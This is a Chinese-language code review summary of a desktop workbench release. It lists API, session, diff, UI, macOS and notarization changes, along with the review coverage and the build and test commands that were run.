- **提示词准入**：`POST /sessions/{id}/prompt` 现在必须配置可执行 kernel，否则 503 且不写入；非 live 会话自动启动 kernel；以 `/skill args` 开头且匹配启用技能的提示词会被展开为技能正文（原文存 `displayText`）。
- **会话与标题**：session 表新增 `title` 列（旧库 ALTER 迁移），rename 写入 DB 并追加 `session/renamed`；GET sessions/summary 返回 title；summary 新增按 maxSeq 的进程内缓存。
- **快照/Diff**：`/snapshots/diff` 支持 `scope=worktree`（HEAD→工作区，1MiB 截断，paths 含未跟踪）；`/revert/stage` 支持可选 `paths` 部分回滚；`/workspace/files` 按根 `.gitignore` 过滤（limit 200/扫描 5000）。
- **Desktop 工作台**：新增 diff scope、行号/分栏、hunk 回滚、评审评论持久化、文件预览/Mermaid、命令面板、会话 pin/rename/unread、每轮 Trust Bar、plan 卡片、草稿/历史/附件、任务输出 SSE、审批/问答交互、布局与主题 token 重做；ANSI 解析器重写；更新器新增 preview 通道；host 自动重启与诊断。
- **macOS 原生**：新增 `ruyi://` 深链、Dock 菜单、Option+Space 全局热键、`flashDock`；引入 CocoaPods 与 3 个插件（`shared_preferences`/`url_launcher`/`file_selector`）。
- **发布**：新增可选证书导入与 notarytool 公证/staple，DMG 哈希在公证后计算；缺少凭据时当前为告警跳过（见 medium/low）。

## 覆盖与验证

- 7 个并行审查员按互斥文件范围覆盖：Go 宿主 14、Workbench 核心 9、Workbench UI（page/composer/timeline）3、Workbench UI（inspector/widgets）7、桌面核心/设置/插件 20、发布/Swift/打包/测试 12，合计 65/65。
- 审查期间工作区有少量清理（[workbench_bloc.dart](../../clients/desktop/lib/features/workbench/presentation/bloc/workbench_bloc.dart)、[widget_test.dart](../../clients/desktop/test/widget_test.dart) 中的调试 print/observer 被移除），结论与行号已按当前工作区核对。
- 已运行：`ocr delegate preview --format json`、`ocr delegate rule --format json`、`go build ./...`、`go vet ./...`、`go test -count=1 ./...`、`flutter analyze lib/`、`flutter test`。
- 14 个被 OCR 排除的文件（unsupported_ext 11 / default_path 3）未计入本次审查。
